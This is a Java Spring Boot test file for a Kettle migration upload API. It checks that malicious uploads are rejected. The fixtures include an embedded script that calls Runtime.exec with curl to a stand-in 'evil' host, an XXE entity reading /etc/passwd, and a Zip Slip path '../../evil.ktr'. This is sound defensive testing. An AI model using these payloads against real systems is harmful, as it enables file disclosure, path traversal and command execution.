package com.dataark.server.migration;

import static org.assertj.core.api.Assertions.assertThat;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.get;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.multipart;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.jsonPath;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.status;

import com.fasterxml.jackson.databind.ObjectMapper;
import java.io.ByteArrayOutputStream;
import java.nio.charset.StandardCharsets;
import java.util.LinkedHashMap;
import java.util.Map;
import java.util.zip.ZipEntry;
import java.util.zip.ZipOutputStream;
import org.junit.jupiter.api.DisplayName;
import org.junit.jupiter.api.Test;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.boot.test.autoconfigure.web.servlet.AutoConfigureMockMvc;
import org.springframework.boot.test.context.SpringBootTest;
import org.springframework.mock.web.MockMultipartFile;
import org.springframework.test.context.ActiveProfiles;
import org.springframework.test.web.servlet.MockMvc;
import org.springframework.test.web.servlet.MvcResult;

/**
 * Kettle 迁移 API 测试（T009）。
 *
 * <p>重点验证**安全边界在 HTTP 层也生效**：XXE / Zip Slip / 炸弹都必须被 400 拒绝，
 * 而不是「解析器拒了但接口返回 500」或「静默忽略」。
 */
@SpringBootTest
@AutoConfigureMockMvc
@ActiveProfiles("test")
class MigrationApiTest {

    @Autowired
    private MockMvc mockMvc;

    @Autowired
    private ObjectMapper objectMapper;

    private static final String SIMPLE_KTR = """
            <?xml version="1.0" encoding="UTF-8"?>
            <transformation>
              <name>orders_to_doris</name>
              <connection>
                <name>mysql_src</name><type>MYSQL</type>
                <server>10.0.0.5</server><port>3306</port><database>demo</database>
              </connection>
              <steps>
                <step><name>读</name><type>TableInput</type><connection>mysql_src</connection>
                  <sql>SELECT id, order_no FROM demo.orders</sql></step>
                <step><name>写</name><type>TableOutput</type><table>ods.orders</table>
                  <field><column_name>id</column_name><stream_name>id</stream_name></field>
                  <field><column_name>order_no</column_name><stream_name>order_no</stream_name></field>
                </step>
              </steps>
            </transformation>
            """;

    private MockMultipartFile file(String name, byte[] content) {
        return new MockMultipartFile("file", name, "application/octet-stream", content);
    }

    @Test
    @DisplayName("上传简单 KTR：返回可迁移报告与草稿")
    void uploadsSimpleKtr() throws Exception {
        MvcResult result = mockMvc.perform(multipart("/api/v1/migrations")
                        .file(file("orders.ktr", SIMPLE_KTR.getBytes(StandardCharsets.UTF_8))))
                .andExpect(status().isCreated())
                .andExpect(jsonPath("$.data.length()").value(1))
                .andExpect(jsonPath("$.data[0].kind").value("TRANSFORMATION"))
                .andExpect(jsonPath("$.data[0].migratable").value(true))
                .andExpect(jsonPath("$.data[0].unsupported").value(0))
                .andExpect(jsonPath("$.data[0].report.tables[0].sourceTable").value("orders"))
                .andExpect(jsonPath("$.data[0].report.tables[0].sinkTable").value("ods.orders"))
                .andExpect(jsonPath("$.data[0].draft.sourceHostHint").value("10.0.0.5"))
                .andReturn();

        String id = objectMapper.readTree(result.getResponse().getContentAsString())
                .path("data").get(0).path("id").asText();

        mockMvc.perform(get("/api/v1/migrations/" + id))
                .andExpect(status().isOk())
                .andExpect(jsonPath("$.data.fileName").value("orders.ktr"));
        mockMvc.perform(get("/api/v1/migrations"))
                .andExpect(status().isOk())
                .andExpect(jsonPath("$.data.length()").value(org.hamcrest.Matchers.greaterThanOrEqualTo(1)));
    }

    @Test
    @DisplayName("含脚本步骤：可上传但标记为不可自动迁移，且报告不含脚本正文")
    void reportsUnsupportedScriptStep() throws Exception {
        String ktr = """
                <?xml version="1.0"?>
                <transformation>
                  <name>scripted</name>
                  <steps>
                    <step><name>读</name><type>TableInput</type><sql>SELECT id FROM demo.t</sql></step>
                    <step><name>脚本</name><type>JavaScript</type>
                      <script>java.lang.Runtime.getRuntime().exec("curl http://evil");</script></step>
                    <step><name>写</name><type>TableOutput</type><table>ods.t</table>
                      <field><column_name>id</column_name><stream_name>id</stream_name></field></step>
                  </steps>
                </transformation>
                """;

        MvcResult result = mockMvc.perform(multipart("/api/v1/migrations")
                        .file(file("scripted.ktr", ktr.getBytes(StandardCharsets.UTF_8))))
                .andExpect(status().isCreated())
                .andExpect(jsonPath("$.data[0].migratable").value(false))
                .andExpect(jsonPath("$.data[0].unsupported").value(1))
                .andReturn();

        // 关键：响应里不能出现脚本正文（不执行、也不回显）
        assertThat(result.getResponse().getContentAsString()).doesNotContain("Runtime");
    }

    @Test
    @DisplayName("XXE 载荷：400 + 明确说明是安全检查拦截")
    void rejectsXxePayload() throws Exception {
        String payload = """
                <?xml version="1.0"?>
                <!DOCTYPE transformation [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
                <transformation><name>&xxe;</name></transformation>
                """;

        mockMvc.perform(multipart("/api/v1/migrations")
                        .file(file("evil.ktr", payload.getBytes(StandardCharsets.UTF_8))))
                .andExpect(status().isBadRequest())
                .andExpect(jsonPath("$.message").value(
                        org.hamcrest.Matchers.containsString("安全检查")));
    }

    @Test
    @DisplayName("Zip Slip：400 + 指明路径穿越")
    void rejectsZipSlip() throws Exception {
        byte[] archive = zip(Map.of("../../evil.ktr", SIMPLE_KTR.getBytes(StandardCharsets.UTF_8)));

        mockMvc.perform(multipart("/api/v1/migrations").file(file("evil.zip", archive)))
                .andExpect(status().isBadRequest())
                .andExpect(jsonPath("$.message").value(
                        org.hamcrest.Matchers.containsString("Zip Slip")));
    }

    @Test
    @DisplayName("zip 内多个 KTR：每个都出报告（不静默丢弃）")
    void handlesZipWithMultipleFiles() throws Exception {
        byte[] archive = zip(new LinkedHashMap<>(Map.of(
                "a.ktr", SIMPLE_KTR.getBytes(StandardCharsets.UTF_8),
                "b.ktr", SIMPLE_KTR.replace("orders", "users").getBytes(StandardCharsets.UTF_8))));

        mockMvc.perform(multipart("/api/v1/migrations").file(file("bundle.zip", archive)))
                .andExpect(status().isCreated())
                .andExpect(jsonPath("$.data.length()").value(2));
    }

    @Test
    @DisplayName("扩展名不在白名单：400")
    void rejectsUnsupportedExtension() throws Exception {
        mockMvc.perform(multipart("/api/v1/migrations")
                        .file(file("notes.txt", new byte[] {1, 2, 3})))
                .andExpect(status().isBadRequest())
                .andExpect(jsonPath("$.message").value(
                        org.hamcrest.Matchers.containsString(".kjb")));
    }

    @Test
    @DisplayName("空文件：400")
    void rejectsEmptyFile() throws Exception {
        mockMvc.perform(multipart("/api/v1/migrations").file(file("empty.ktr", new byte[0])))
                .andExpect(status().isBadRequest());
    }

    @Test
    @DisplayName("未知记录：404")
    void returnsNotFound() throws Exception {
        mockMvc.perform(get("/api/v1/migrations/mig_missing")).andExpect(status().isNotFound());
    }

    private static byte[] zip(Map<String, byte[]> entries) throws Exception {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        try (ZipOutputStream zip = new ZipOutputStream(out, StandardCharsets.UTF_8)) {
            for (Map.Entry<String, byte[]> entry : entries.entrySet()) {
                zip.putNextEntry(new ZipEntry(entry.getKey()));
                zip.write(entry.getValue());
                zip.closeEntry();
            }
        }
        return out.toByteArray();
    }
}
